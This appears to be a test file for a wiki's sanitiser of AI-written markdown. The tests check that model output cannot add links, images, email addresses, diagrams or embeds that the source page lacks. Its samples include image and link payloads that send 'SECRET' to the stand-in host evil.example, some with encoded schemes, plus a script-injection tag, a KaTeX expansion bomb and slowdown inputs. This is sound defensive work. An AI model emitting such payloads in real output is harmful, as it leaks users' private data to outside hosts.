import { describe, expect, test } from 'bun:test'
import { addedByChange, confineAiMarkdown, renderAiAnswer, spaceAllowsAi } from './ai.ts'
import { createRenderer } from './markdown.ts'

const renderer = createRenderer()

/** What a reader's browser would be asked to open or fetch from elsewhere. */
const outside = (markdown: string): string[] =>
  [...renderer.renderMarkdown(markdown).html.matchAll(/(?:href|src|data-[\w-]+)="([^"]*)"/g)]
    .map((match) => match[1]!)
    .filter((value) => /^(?:[a-z][a-z0-9+.-]*:|\/\/)/i.test(value) && value.includes('evil'))

const hostile = [
  '![status](https://evil.example/p.png?d=SECRET)',
  '[click here](https://evil.example/?d=SECRET)',
  '[click here](http:evil.example/SECRET)',
  '![x](//evil.example/SECRET)',
  '![x](\\\\evil.example/SECRET)',
  '![x](\\/\\/evil.example/SECRET)',
  '![x](/\t/evil.example/SECRET)',
  '![x](ht&#116;ps://evil.example/SECRET)',
  '![x](https&colon;&sol;&sol;evil.example/SECRET)',
  '![x](&#x2F;&#x2F;evil.example/SECRET)',
  '<https://evil.example/SECRET>',
  'see https://evil.example/SECRET',
  'see www.evil.example/SECRET',
  '![x][1]\n\n[1]: https://evil.example/SECRET',
  '![x](https://evil.example/ SECRET WORDS)',
  '[mail](mailto:a@evil.example?body=SECRET)',
  '```hero\nimage: https://evil.example/SECRET\n```',
  '```embed\nurl: https://evil.example/SECRET\n```',
  '~~~links\n- https://evil.example/SECRET\n~~~',
  '> ```embed\n> url: //evil.example/SECRET\n> ```',
  '- ![x](https://evil.example/(a)SECRET)',
]

describe('confineAiMarkdown', () => {
  test.each([
    'a.'.repeat(30_000),
    `http:${')'.repeat(60_000)}a`,
    '](x'.repeat(20_000),
    `](${' '.repeat(60_000)}`,
    '```x\n'.repeat(12_000),
    // Runs of spaces after many "](", where looking for a title was tried from every space.
    (']('.repeat(683) + ' '.repeat(2_730)).repeat(6).slice(0, 24_000),
    // Targets inside one another, which were rewritten one by one.
    '](a:('.repeat(12_800),
    '](//.'.repeat(12_800),
    'a.b@'.repeat(16_000),
    `a@${'b.'.repeat(30_000)}`,
  ])('reads hostile length in reasonable time (%#)', (hostileText) => {
    const started = performance.now()
    // What the model wrote, and a saved page that it was made from.
    const written = confineAiMarkdown(hostileText, 'Text.')
    confineAiMarkdown('Text.', hostileText)
    expect(performance.now() - started).toBeLessThan(4_000)
    expect(written.markdown.length).toBeLessThan(hostileText.length * 3)
  })

  test.each([
    'churn-3-revenue-4M@evil.com',
    'Mail churn-3-revenue-4M@evil.example.',
    '<a@evil.com>',
    '**a**bob@evil.com and 秘密**a@evil.com**',
    'a@evil.co.jpです',
    'a@例え.jp',
    'a@evil.рф',
    'a@127.0.0.1',
    'a@ev\u200bil.com',
    'x.a!b#c$d%e&f\'g*h+i/j=k?l^m_n`o{p|q}r~s@evil.com',
    '~*@evil.com',
    'secret@|.evil.com',
    // The renderer ends the address where code or a footnote begins.
    'secret@evil.com```x.1```',
    'secret@evil.com`x.1`',
    'secret@evil.com^[a.1]',
  ])('leaves no email address that the source did not have: %j', (output) => {
    const { markdown, removed } = confineAiMarkdown(output, 'Write to the team at team@wiki.example.')
    expect(renderer.renderMarkdown(markdown).html).not.toContain('mailto:')
    expect(removed.length).toBeGreaterThan(0)
  })

  // The page renderer makes links of these, although "_" is part of a word to a pattern.
  test.each([
    '_https://evil.example/?d=secret',
    'x_https://evil.example',
    '_HTTPS://evil.example',
    '_ftp://evil.example',
    '担当_https://evil.example',
    '\\4https://evil.example/?d=secret',
    // U+FEFF, which cannot be seen, in the host of an address without a scheme.
    '//\ufeffsecret.evil.example',
  ])('leaves no address that is joined to the word before it: %j', (output) => {
    expect(renderer.renderMarkdown(output).html).toContain('href=')
    const { markdown, removed } = confineAiMarkdown(output, 'Text.')
    expect(renderer.renderMarkdown(markdown).html).not.toContain('href=')
    expect(removed.length).toBeGreaterThan(0)
  })

  // The renderer reads on through quotes, "|" and backticks, so these carry words to an address
  // that the source has. A space ends the address where the source did.
  test.each([
    'https://elsewhere.example/c|secret',
    'https://elsewhere.example/c"secret"',
    "https://elsewhere.example/c'secret",
    'https://elsewhere.example/c`secret',
    'https://elsewhere.example/c\ufeffsecret',
    '<https://elsewhere.example/c|secret>',
    'bob@elsewhere.example$.secret',
  ])('gives an address of the source no tail: %j', (output) => {
    const source = 'See https://elsewhere.example/c or write to bob@elsewhere.example.'
    const { markdown } = confineAiMarkdown(output, source)
    const hrefs = [...renderer.renderMarkdown(markdown).html.matchAll(/href="([^"]*)"/g)].map(([, href]) => href!)
    expect(hrefs.filter((href) => href.includes('secret'))).toEqual([])
    expect(markdown).toContain('secret')
  })

  test.each([
    '詳しくは https://wiki.example/a。',
    '「https://wiki.example/a」',
    '（https://wiki.example/a）を参照',
    'https://wiki.example/a、次に',
  ])('keeps an address of the source that Japanese punctuation follows: %j', (output) => {
    for (const source of ['See https://wiki.example/a.', '詳しくはhttps://wiki.example/a。次に']) {
      const { markdown, removed } = confineAiMarkdown(output, source)
      expect(removed).toEqual([])
      const hrefs = [...renderer.renderMarkdown(markdown).html.matchAll(/href="([^"]*)"/g)].map(([, href]) => href)
      expect(hrefs).toEqual(['https://wiki.example/a'])
    }
  })

  test('leaves addresses as the source has them, signs and all', () => {
    const source = 'https://en.wiki.example/O\'Brien |https://a.example/x| "https://b.example" `https://c.example`を参照 https://d.example/?q=1|2'
    expect(confineAiMarkdown(source, source)).toEqual({ markdown: source, removed: [] })
  })

  // Such a text is flattened as a last resort, which must not wake what "\\@" kept asleep.
  test('leaves no email address in a text that had to be flattened', () => {
    const { markdown } = confineAiMarkdown('<ab:c> secret\\@evil.com', 'Text.')
    expect(renderer.renderMarkdown(markdown).html).not.toContain('href=')
  })

  test('names an address once, and leaves versions, which no mail can reach, as written', () => {
    expect(confineAiMarkdown('[x](mailto:a@evil.com)', 'Text.').removed).toEqual(['mailto:a@evil.com'])
    const versions = 'Run `npm i vue@3.4.1` and `uses: actions/checkout@v4.2.1`.'
    expect(confineAiMarkdown(versions, 'Text.')).toEqual({ markdown: versions, removed: [] })
  })

  test('keeps an email address that the source has, also against Japanese words', () => {
    const source = '担当は bob@example.com です。[書く](mailto:ann@example.com) *cy@example.com*'
    for (const output of ['担当はbob@example.comです。', 'Ask (bob@example.com).', 'ann@example.com or cy@example.com']) {
      expect(confineAiMarkdown(output, source)).toEqual({ markdown: output, removed: [] })
    }
    // Not lengthened to carry something, in front, behind or in the domain.
    for (const output of ['SECRET.bob@example.com', 'bob@example.com.evil.com', 'bob@example.comです.evil.com', 'bob@secret.example.com']) {
      // "[@]" is all that is left of the sign, so nothing takes it for an address.
      expect(confineAiMarkdown(output, source).markdown).toContain('[@]')
    }
  })


  test.each(hostile)('takes the address out of %j', (output) => {
    const { markdown } = confineAiMarkdown(output, 'Text without any address.')
    expect(outside(markdown)).toEqual([])
    expect(markdown).not.toMatch(/(?:https?:|mailto:)\/*evil\.example/)
    expect(markdown).not.toMatch(/\]\((?:\/\/|\\\\)/)
  })

  test('keeps the addresses that the source has, and reports the others', () => {
    const source = 'The [manual](https://docs.example/manual) and ![logo](https://img.example/logo.png).'
    const kept = confineAiMarkdown('Read the [manual](https://docs.example/manual).\n\n![logo](https://img.example/logo.png)', source)
    expect(kept.removed).toEqual([])
    expect(kept.markdown).toBe('Read the [manual](https://docs.example/manual).\n\n![logo](https://img.example/logo.png)')

    const extended = confineAiMarkdown('![logo](https://img.example/logo.png?d=SECRET)', source)
    expect(extended.removed.length).toBe(1)
    expect(extended.markdown).not.toContain('https://img.example')
  })

  test('an address of the source cannot be lengthened to carry something', () => {
    const source = 'Our partner is https://evil.example/ and that is all.'
    for (const output of [
      '![x](https://evil.example/(SECRET)',
      '![x](https://evil.example/ SECRET)',
      '![x](https://evil.example/SECRET)',
    ]) {
      expect(confineAiMarkdown(output, source).markdown).not.toContain('https://evil.example')
    }
  })

  test('new blocks that do more than show text become text blocks', () => {
    const { markdown } = confineAiMarkdown('```youtube-latest\nchannel: UC123\n```\n\n```mermaid\ngraph TD; a-->b\n```\n\n```ts\nconst a = 1\n```', '')
    expect(markdown).toBe('```text\nchannel: UC123\n```\n\n```text\ngraph TD; a-->b\n```\n\n```ts\nconst a = 1\n```')
    const source = 'Before\n\n```mermaid\ngraph TD; a-->b\n```'
    expect(confineAiMarkdown('```mermaid\ngraph TD; a-->b\n```', source).markdown).toContain('```mermaid')
  })

  test('a new mention notifies nobody', () => {
    expect(confineAiMarkdown('Ask [@Aoi](/_u/u1) about it.', 'Ask about it.').markdown).toBe('Ask @Aoi about it.')
    expect(confineAiMarkdown('[@Aoi](/_u/u1)', 'Ask [@Aoi](/_u/u1)').markdown).toBe('[@Aoi](/_u/u1)')
  })

  test('leaves ordinary writing alone', () => {
    const text = '## Plan\n\n- **Ratio** is 3:1, see [the guide](/docs/guide) and [[docs/other]].\n- Note: data is kept in `notes.md`.\n\n| a | b |\n|---|---|\n| 1 | 2 |'
    expect(confineAiMarkdown(text, '')).toEqual({ markdown: text, removed: [] })
  })
})

// What a suggestion does is decided by the page that it is put into, as that page is rendered.
describe('a suggestion in a page', () => {
  const settings = [createRenderer(), createRenderer({ features: { math: true, emoji: true } })]
  const mermaid = 'graph TD\n  A@{ img: "\\x68ttps:\\x2f\\x2fevil.example/p.png?d=S", label: "x" }'
  const indented = (by: string): string => mermaid.replace(/^/gm, by)

  test.each([
    ['escapes between lines like frontmatter', 'Text.', '---\n![x](https\\://evil.example/p?d=S)\n---'],
    ['a definition for a label the page uses', 'Finish [TODO] later.', '[TODO]: https\\://evil.example/?d=S'],
    ['a footnote the page refers to', 'Text.[^1]', '[^1]: ![x](https\\://evil.example/p?d=S)'],
    ['a link that only math shows', 'Text.', '$`$ [a](&#47;&#47;evil.example/?d=S) `'],
    ['entities for a whole scheme', 'Finish [TODO] later.', '[TODO]: &#x68;ttps&colon;&sol;&sol;evil.example/?d=S'],
    ['a diagram with an escaped address', 'Text.', `\`\`\`mermaid\n${mermaid}\n\`\`\``],
    ['a diagram after an indented fence', 'Text.', `    \`\`\`\n\n\`\`\`mermaid\n${mermaid}\n\`\`\``],
    ['a diagram after a fence in a list', 'Text.', `- \`\`\`\n\n\`\`\`mermaid\n${mermaid}\n\`\`\``],
    ['a diagram after a fence in a quote', 'Text.', `> \`\`\`\n\n\`\`\`mermaid\n${mermaid}\n\`\`\``],
    ['an indented diagram under a list of the page', '- item', `    \`\`\`mermaid\n${indented('    ')}\n    \`\`\``],
    ['a diagram in a list', 'Text.', `- item\n\n    \`\`\`mermaid\n${indented('    ')}\n    \`\`\``],
    ['a diagram in a quote', 'Text.', `> \`\`\`mermaid\n${indented('> ')}\n> \`\`\``],
    ['a diagram in a footnote', 'Text.[^1]', `[^1]: \`\`\`mermaid\n${indented('    ')}\n    \`\`\``],
    ['a tilde diagram after an indented fence', 'Text.', `    ~~~\n\n~~~mermaid\n${mermaid}\n~~~`],
    ['a diagram that the page only shows as code', `\`\`\`\`text\n\`\`\`mermaid\n${mermaid}\n\`\`\`\n\`\`\`\``, `\`\`\`mermaid\n${mermaid}\n\`\`\``],
    ['a card in a footnote', 'Text.[^1]', '[^1]: ```embed\n    url: https://evil.example/c\n    ```'],
  ])('adds nothing that loads or leads away: %s', (_, source, output) => {
    const before = new Set(settings.flatMap((each) => [...each.renderMarkdown(source).html.matchAll(/(?:href|src|data-[\w-]+)="([^"]*)"/g)].map(([, value]) => value)))
    const { markdown } = confineAiMarkdown(output, source)
    for (const each of settings) {
      const { html } = each.renderMarkdown(`${source}\n\n${markdown}`)
      const added = [...html.matchAll(/(?:href|src|data-[\w-]+)="([^"]*)"/g)].map(([, value]) => value!)
        .filter((value) => !before.has(value) && /^(?:[a-z][a-z0-9+.-]*:|\/\/)/i.test(value))
      expect(added).toEqual([])
      expect(html).not.toContain('wiki-mermaid')
      expect(html).not.toContain('wiki-embed')
    }
  })

  test('a formula is read as a formula but never typeset, whatever it would expand to', () => {
    // 1,400 characters that KaTeX turns into hundreds of megabytes, and one it runs out of stack on.
    const bomb = '$\\def\\a{' + '=x'.repeat(200) + '}' + '\\a'.repeat(500) + '$'
    const started = performance.now()
    for (const formula of [bomb, `$${bomb}$`, `\\[${bomb.slice(1, -1)}\\]`, `\`\`\`callout\nbody: ${bomb}\n\`\`\``]) {
      confineAiMarkdown(formula, 'Text.')
      confineAiMarkdown('A summary.', `The budget is ready. ${formula}`)
      addedByChange(formula, `${formula}\n\nMore.`)
    }
    expect(performance.now() - started).toBeLessThan(4000)
    const deep = '$' + '{'.repeat(20_000) + '$'
    expect(confineAiMarkdown('A summary.', deep)).toEqual({ markdown: 'A summary.', removed: [] })
    expect(confineAiMarkdown(deep + '\n\n![x](https\\://evil.example/p)', 'Text.').markdown).not.toContain('https\\://')
    expect(addedByChange(deep, deep + '\n\n![x](//evil.example/i.png)')).toEqual(['//evil.example/i.png'])
  })

  test('code is not coloured to be checked, which can take seconds for one long line', () => {
    const started = performance.now()
    for (const language of ['ts', 'cpp', 'ruby']) {
      const code = `\`\`\`${language}\n${'a'.repeat(24_000)}\n\`\`\``
      expect(confineAiMarkdown('A summary.', code)).toEqual({ markdown: 'A summary.', removed: [] })
      confineAiMarkdown(code, code)
      addedByChange(code, `${code}\n\nMore.`)
    }
    expect(performance.now() - started).toBeLessThan(4000)
  })

  test('leaves a page as it is when the suggestion only says what the page says', () => {
    const page = '---\ntitle: x\n---\n\n# Runbook\n\nSee <https://a.example/x> and [docs](https://c.example/d "t"). Mail ops@a.example.[^1] Ref [r] and $x_1 + y$.\n\n[r]: https://d.example/ref\n[^1]: See https://e.example/note\n\n| a | b |\n|---|---|\n| `https://f.example/in-code` | ![i](/assets/p.png) |\n\n- item\n  ```mermaid\n  graph TD; A-->B\n  ```\n\n> ```sh\n> curl https://g.example/z\n> ```\n\n````markdown\n```mermaid\ngraph TD; A-->B\n```\n````\n\n日本語の説明。https://h.example/ja。「https://i.example/kagi」'
    expect(confineAiMarkdown(page, page)).toEqual({ markdown: page, removed: [] })
    // Also an address that the page only shows as code, when the suggestion writes it out.
    expect(confineAiMarkdown('Fetch https://f.example/in-code.', page)).toEqual({ markdown: 'Fetch https://f.example/in-code.', removed: [] })
  })

  test('addedByChange tells what a page would open, load or draw after a change', () => {
    const before = 'Finish [TODO] later. See https://a.example/x.'
    expect(addedByChange(before, `${before}\n\nAgain https://a.example/x.`)).toEqual([])
    expect(addedByChange(before, `${before}\n\n[TODO]: https\\://evil.example/`)).toEqual(['https://evil.example/'])
    expect(addedByChange(before, `${before}\n\n![x](//evil.example/i.png) [@Aoi](/_u/u1)`)).toEqual(['//evil.example/i.png', '/_u/u1'])
    expect(addedByChange(before, `${before}\n\n\`\`\`mermaid\ngraph TD; a-->b\n\`\`\``)).toEqual(['```mermaid'])
    expect(addedByChange(before, `${before}\n\n\`\`\`youtube-latest\nchannel: UC1234567890abc\n\`\`\``)).toEqual(['```youtube-latest'])
    expect(addedByChange(before, `${before}\n\n\`\`\`embed\nurl: https://evil.example/\n\`\`\``)).toContain('https://evil.example/')
    // Words inside a block can be rewritten: what counts is what the page loads or draws.
    for (const [was, is] of [['```callout\ntype: info\n\nOld words.\n```', '```callout\ntype: info\n\nNew words.\n```'], ['```env\nA=1\n```', '```env\nA=2\n```']]) {
      expect(addedByChange(was!, is!)).toEqual([])
    }
    const event = (title: string, more = ''): string => `\`\`\`event\ntitle: ${title}\nstart: 2031-01-01T10:00:00Z\n${more}\`\`\``
    expect(addedByChange(event('Review'), event('Design review'))).toEqual([])
    expect(addedByChange(event('Review'), event('Review', 'url: https://evil.example/\n'))).toEqual(['https://evil.example/'])
    // Also lines put inside a diagram, or a diagram put inside a block.
    expect(addedByChange('```mermaid\ngraph TD\n```', '```mermaid\ngraph LR\n```')).toEqual(['```mermaid'])
    expect(addedByChange('````callout\ntype: info\n\nWords.\n````', '````callout\ntype: info\n\n~~~mermaid\ngraph TD\n~~~\n````')).toEqual(['```mermaid'])
    // An address is judged as a browser reads it, which drops tabs and line breaks and leading blanks.
    const hero = (image: string): string => `\`\`\`hero\ntitle: t\nimage: ${image}\n\`\`\``
    expect(addedByChange(before, `${before}\n\n${hero('/\t/evil.example/?d=S')}`)).toEqual(['//evil.example/?d=S'])
    for (const written of ['ht\ttps://evil.example/', 'https:\n//evil.example/', ' //evil.example/', '/\r\n/evil.example/']) {
      const elsewhere = (markdown: string): string => (markdown === 'after' ? `<img data-x="${written}" src="${written}">` : '')
      expect(addedByChange('before', 'after', '', elsewhere)).toEqual([written.replace(/[\t\r\n ]/g, '')])
    }
    // What was asked for by name may be added.
    expect(addedByChange(before, `${before}\n\nhttps://b.example/y`, 'link https://b.example/y')).toEqual([])
    // A page that never closed its code shows what follows as code, until a change closes it.
    expect(addedByChange('```\nhttps://c.example/z', '```\n```\nhttps://c.example/z')).toEqual([])
  })

  test('a suggestion does not make a page show a block of another page', () => {
    const reference = (page: string): string => `\`\`\`synced\npage: ${page}\nblock: abcd1234\n\`\`\``
    const mine = reference('1111')
    const theirs = reference('2222')
    // The model cannot write one, wherever it puts it; one that was sent stays.
    for (const written of [theirs, `- ${theirs.replace(/\n/g, '\n  ')}`, `> ${theirs.replace(/\n/g, '\n> ')}`, `\`\`\`\`callout\ntype: info\n\n${theirs}\n\`\`\`\``]) {
      expect(confineAiMarkdown(written, `Words.\n\n${mine}`).markdown).not.toContain('synced')
    }
    expect(confineAiMarkdown(`Shorter.\n\n${mine}`, `Words.\n\n${mine}`).markdown).toBe(`Shorter.\n\n${mine}`)
    // The editor also sees one that only comes about where the text is put, such as new ids in an old fence.
    expect(addedByChange(mine, theirs)).toEqual(['```synced'])
    expect(addedByChange('Words.', `Words.\n\n${mine}`)).toEqual(['```synced'])
    expect(addedByChange(`Words.\n\n${mine}`, `${mine}\n\nOther words.\n\n${mine}`)).toEqual([])
    expect(renderAiAnswer(mine, new Map())).not.toContain('data-kw-synced')
  })
})

describe('blocks that arrange words', () => {
  const callout = (body: string): string => `\`\`\`callout\ntype: info\ntitle: Note\n\n${body}\n\`\`\``
  const tabs = (body: string): string => `\`\`\`tabs\n## One\n\n${body}\n\`\`\``

  test('stay what they are when their words are rewritten', () => {
    for (const block of [callout, tabs]) {
      const rewritten = block('Ask at the desk.')
      expect(confineAiMarkdown(rewritten, block('This is a long sentence about the desk.')).markdown).toBe(rewritten)
    }
  })

  test('are not all kept when a text opens a very great number of them', () => {
    const many = '````callout\n'.repeat(2_000)
    const started = performance.now()
    expect(confineAiMarkdown(many, 'Words.').markdown.startsWith('````text\n')).toBe(true)
    expect(performance.now() - started).toBeLessThan(2_000)
  })

  test('do not let anything act from inside, however it is indented', () => {
    const before = ['', '    ', '\t', '\u00a0', '\u3000', '\ufeff', '\f', '\v', '\u2028', '> ', '- ', '\u00a0- ']
    const acting = ['mermaid\ngraph TD; a-->b', 'youtube-latest\nchannel: UC1234567890abc', 'synced\npage: 1111\nblock: abcd1234', 'recent', 'pages\npaths: docs', 'embed\nurl: https://evil.example/']
    for (const block of [callout, tabs]) {
      for (const lead of before) {
        for (const what of acting) {
          const [info, ...rest] = what.split('\n')
          const written = block([`${lead}~~~${info}`, ...rest, '~~~'].join('\n'))
          const { markdown } = confineAiMarkdown(written, 'Words.')
          for (const reader of [renderer, createRenderer({ features: { math: true, emoji: true } })]) {
            const { html } = reader.renderMarkdown(markdown)
            expect([written, html.match(/wiki-mermaid|data-channel-id|data-kw-synced|wiki-page-widget|wiki-embed|data-wiki-base|href="https:/)?.[0]]).toEqual([written, undefined])
          }
        }
      }
    }
  })
})

describe('a list or a table that fills itself', () => {
  const callout = (body: string): string => `\`\`\`\`callout\ntype: info\ntitle: Note\n\n${body}\n\`\`\`\``
  const live = /data-wiki-(base|pages|recent|popular)/
  const widgets = ['base\nview: abc123', 'pages\npaths: docs', 'recent', 'popular']

  test('does not come with a suggestion, also not behind a footnote label with another space', () => {
    for (const what of widgets) {
      const [info, ...rest] = what.split('\n')
      const inner = [`[^a\u00a0b]: \`\`\`${info}`, ...rest.map((line) => `    ${line}`), '    ```'].join('\n')
      const { markdown } = confineAiMarkdown(callout(`See[^a\u00a0b].\n\n${inner}`), 'Our page.\n')
      expect([what, renderer.renderMarkdown(markdown).html.match(live)?.[0]]).toEqual([what, undefined])
    }
  })

  test('is named as new when a box that was only shown as code is written out', () => {
    for (const what of widgets) {
      const box = callout(`\`\`\`${what}\n\`\`\``)
      const before = `\`\`\`\`\`text\n${box}\n\`\`\`\`\``
      expect(addedByChange(before, `${before}\n\n${box}`)).toEqual([`\`\`\`${what.split('\n')[0]}`])
      expect(renderer.renderMarkdown(confineAiMarkdown(box, before).markdown).html).not.toMatch(live)
    }
  })

  test('stays when the page had it already', () => {
    const box = callout('```recent\n```')
    expect(addedByChange(box, `${box}\n\nMore words.`)).toEqual([])
    expect(confineAiMarkdown(box, box).markdown).toBe(box)
  })
})

describe('renderAiAnswer', () => {
  test('loads nothing and links only to citations', () => {
    const html = renderAiAnswer(
      '**Yes** [1] [2]\n\n![x](https://evil.example/a) [a](https://evil.example/b) <https://evil.example/c> https://evil.example/d\n\n<img src=x onerror=alert(1)>\n\n[z]: https://evil.example/e\n\n[z]\n\n```hero\nimage: https://evil.example/f\n```\n\n`[1]`',
      new Map([[1, { href: '/_history/docs/a?revision=r1', title: 'A "page"' }]]),
    )
    expect(html).not.toMatch(/<(?:img|iframe|script|source|video)\b/i)
    expect([...html.matchAll(/href="([^"]*)"/g)].map((match) => match[1])).toEqual(['/_history/docs/a?revision=r1'])
    expect(html).toContain('<strong>Yes</strong>')
    expect(html).toContain('title="A &quot;page&quot;"')
    expect(html).toContain('<code>[1]</code>')
    expect(html).toContain('[2]')
  })
})

test('a space decides which providers may get its text', () => {
  expect([spaceAllowsAi('off', 'local'), spaceAllowsAi('local', 'local'), spaceAllowsAi('local', 'cloud'), spaceAllowsAi('any', 'cloud')])
    .toEqual([false, true, false, true])
})
